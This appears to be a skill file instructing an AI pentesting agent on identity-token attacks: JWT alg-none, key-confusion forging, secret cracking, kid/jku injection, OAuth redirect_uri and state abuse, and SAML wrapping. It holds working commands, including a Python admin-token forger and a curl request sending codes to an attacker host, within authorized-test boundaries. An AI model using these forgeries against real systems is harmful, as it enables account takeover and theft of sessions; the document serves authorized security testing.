---
name: jwt-oauth
description: "Invoke this skill for deep identity-token testing on an authorized target: a JWT that must be forged or confused (alg none, HS/RS key confusion, kid/jku/x5u injection, weak-secret cracking, claim or audience tampering), refresh-token or session-cookie confusion, or an OAuth/OIDC/SAML flow whose redirect_uri, state, PKCE, token leakage or assertion wrapping needs review. Complements api-security, which covers the broad API surface; this is the identity-protocol deep dive."
---

# JWT, OAuth, OIDC and SAML Deep Dive

The counterpart of the JWT/OAuth bullets in `api-security` Phase 2: same authorized engagement, far more depth. The standing finding quality gates and the adversarial gate in your system prompt apply throughout. A token finding is confirmed only when a forged or replayed token is accepted by the target and reaches a privilege the legitimate token did not.

## Boundaries

- Forge and replay tokens only against accounts and resources created for the test, or with written scope.
- Never harvest real users' tokens, authorization codes, or assertions. One of your own is enough evidence.
- Cracking and spraying stay inside the engagement's rate and lockout budget. Stop on the first lockout signal.
- Keep every artifact: the original token, the forged token, the exact request, the exact response.

## When to use

1. The app issues JWTs, opaque session cookies, refresh tokens, or signed URLs.
2. An OAuth 2.0 / OIDC login, consent, device-code, or token-exchange flow is in scope.
3. SSO via SAML or OIDC is the authentication boundary.
4. You have already mapped endpoints with `api-recon` and now need to break the identity layer.

## JWT structure and quick decode

```text
header.payload.signature      base64url(header) . base64url(claims) . signature
```

```bash
# decode without verification
cut -d. -f1-2 <<<"$TOKEN" | tr '.' '\n' | while read -r p; do
  echo "${p}==" | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
done
# role/aud/iss/kid sweep of the claims
echo "$PAYLOAD" | jq '{alg:.alg, kid:.kid, iss, aud, sub, exp, scope, role}'
```

Note every header field (`alg`, `kid`, `jku`, `x5u`, `typ`, `cty`) and every trust-relevant claim (`iss`, `aud`, `sub`, `exp`, `nbf`, `scope`, `role`, `groups`).

## JWT attack checklist

- [ ] `alg: none` (case variants `None`, `NONE`, trailing whitespace): strip the signature, keep the trailing dot.
- [ ] Algorithm confusion: target verifies RS256/ES256 but accepts HS256 signed with the public key as HMAC secret. Pull `/.well-known/jwks.json`, rebuild the PEM, forge.
- [ ] Weak HMAC secret: crack offline against a wordlist.
- [ ] `kid` injection: path traversal (`../../dev/null`), SQLi, or command injection inside the key lookup.
- [ ] `jku` / `x5u` header pointing at an attacker-controlled (in-scope) URL hosting a JWKS, when the verifier fetches without an allowlist.
- [ ] Embedded `jwk` header trusted by the verifier.
- [ ] Claim tampering: `sub`, `role`, `groups`, `is_admin`, `tenant`, `scope` after re-signing with a recovered key.
- [ ] `aud`/`iss` confusion: a token minted for another service in the same estate accepted here.
- [ ] Expired / `nbf`-future tokens still accepted (no exp check).
- [ ] Key reuse: the same key across environments or services.
- [ ] Signature stripping on cookie or header variants (`Authorization`, `X-Auth-Token`, cookie).

## Crack and forge

```bash
# hashcat mode 16500 = JWT (HS256/384/512); extract the full token
hashcat -m 16500 -a 0 token.txt /opt/wordlists/rockyou.txt
# john alternative
john --wordlist=/opt/wordlists/rockyou.txt --format=HMAC-SHA256 token.txt

# key confusion: derive the public key PEM, then sign HS256 with it
openssl x509 -in pub.crt -pubkey -noout > pub.pem
python3 - <<'PY'
import sys, hmac, hashlib, base64, json
pem = open("pub.pem","rb").read()
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=")
hdr = b64(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
pl  = b64(json.dumps({"sub":"admin","role":"admin"}).encode())
sig = b64(hmac.new(pem, hdr+b"."+pl, hashlib.sha256).digest())
print((hdr+b"."+pl+b"."+sig).decode())
PY
```

`jwt_tool token.txt -M at -pt "sub=admin" -C -d /opt/wordlists/rockyou.txt` automates the same sweep when installed; verify it exists before relying on it.

## OAuth 2.0 / OIDC flaws

- [ ] `redirect_uri`: open redirect, subdomain/path traversal (`https://app.example.com.evil/`), partial match (`https://app.example.com/../evil`), missing exact match, extra `redirect_uri` parameter (HPP), or post-redirect-URI leakage of the code.
- [ ] Missing or unvalidated `state`: CSRF that plants your authorization code in the victim's session (login CSRF).
- [ ] PKCE downgrade: public client accepts a flow without `code_challenge`, or `code_verifier` not bound to the code.
- [ ] Authorization code replay: same code exchangeable twice, or no single-use enforcement.
- [ ] Token leakage: code or access token in `Referer`, browser history, logs, or a GET callback.
- [ ] Implicit flow returning tokens in the fragment, or `response_type=token` accepted.
- [ ] Scope upgrade: request broader `scope` than the client is registered for.
- [ ] `mix-up`: two identity providers, client exchanges a code/assertion minted by the other.
- [ ] Open dynamic client registration, or `client_secret` returned to a public client.
- [ ] ID token validation gaps on the RP side: signature, `aud`, `iss`, `nonce`, `azp`, `exp` unchecked. Forge an unsigned ID token (`alg: none`) or one signed by a self-registered client key.
- [ ] Refresh-token confusion: refresh token accepted by a different client, never rotated, or usable after password change.

```bash
# watch the callback for code/state and try a tampered redirect
curl -si "https://{target}/authorize?client_id={cid}&redirect_uri=https://{attacker-host}/cb&response_type=code&scope=openid&state=x"
```

## SAML (summary)

At a summary level, look for XML Signature Wrapping (XSW): move the signed `Assertion` into an unsigned location while the parser processes the unsigned one the SP reads. Also check comment-injection tricks in `NameID`, unsigned assertions accepted, `AudienceRestriction` unchecked, and `RelayState` used as a redirect. Keep it to a wrapped assertion against your own account; never forge a real user's.

## Token leakage and session confusion

- [ ] JWT in a URL, `localStorage`, or a cookie without `HttpOnly`/`Secure`/`SameSite`.
- [ ] Access and refresh token interchangeable.
- [ ] Logout does not revoke; a stolen refresh token still works.
- [ ] Cross-service: a token from the marketing site accepted by the admin API.
- [ ] Cookie vs header precedence: send both, see which wins.

## Code-side review (blacklist gadgets)

When source is available, grep for JWT libraries and insecure options: `algorithms: ["none"]`, `verify=False`, `jsonwebtoken` with no `algorithms` option, `jwt.decode` used without verification, `jose` with `allowInsecureKeySizes`, hardcoded `secret`, and OAuth clients with a wildcard redirect or missing `state`/PKCE check.

## Environment notes for this platform

- The worker has python3, curl, jq and openssl; `jwt_tool`, `hashcat` and `john` are Kali additions installed only at runtime and may be absent. The python3 snippets above are the fallback.
- Network access goes through the egress proxy; the JWKS host, the target, and any callback host must be in the approved scope. Register the OOB callback host with `network_access` first.
- Wordlists live under `/opt/wordlists` in the image (`./wordlists/` locally).

## Completion self-check

- [ ] every attempted attack recorded with its result, including the negative ones
- [ ] the accepted forged token (or OAuth bypass) is bound to a real captured request/response
- [ ] no real user token, code, or assertion was collected
